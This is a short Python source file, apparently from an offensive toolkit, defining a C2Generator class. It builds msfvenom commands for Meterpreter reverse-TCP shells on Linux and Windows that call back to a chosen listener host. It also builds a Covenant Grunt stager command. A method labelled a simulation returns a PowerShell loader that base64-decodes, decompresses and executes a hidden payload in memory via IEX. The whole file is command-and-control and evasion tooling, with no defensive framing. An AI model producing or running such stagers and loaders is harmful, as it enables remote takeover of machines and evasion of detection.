from utils.logger import log_info, log_error, log_warning

class C2Generator:
    def __init__(self, lhost, lport, framework="msf"):
        self.lhost = lhost
        self.lport = lport
        self.framework = framework

    def generate_stager(self, os="linux"):
        if self.framework == "msf":
            if os == "linux":
                return f"msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST={self.lhost} LPORT={self.lport} -f elf -o shell"
            elif os == "windows":
                return f"msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST={self.lhost} LPORT={self.lport} -f exe -o shell.exe"
        elif self.framework == "covenant":
             return f"GruntStager --LHOST {self.lhost} --LPORT {self.lport} --Format PowerShell"
        
        return "Unknown framework"

    def generate_obfuscated_loader(self):
        # Simulation
        return """
        $s=New-Object IO.MemoryStream(,[Convert]::FromBase64String("H4sIA..."));
        IEX (New-Object IO.StreamReader(New-Object IO.Compression.GzipStream($s,[IO.Compression.CompressionMode]::Decompress))).ReadToEnd();
        """
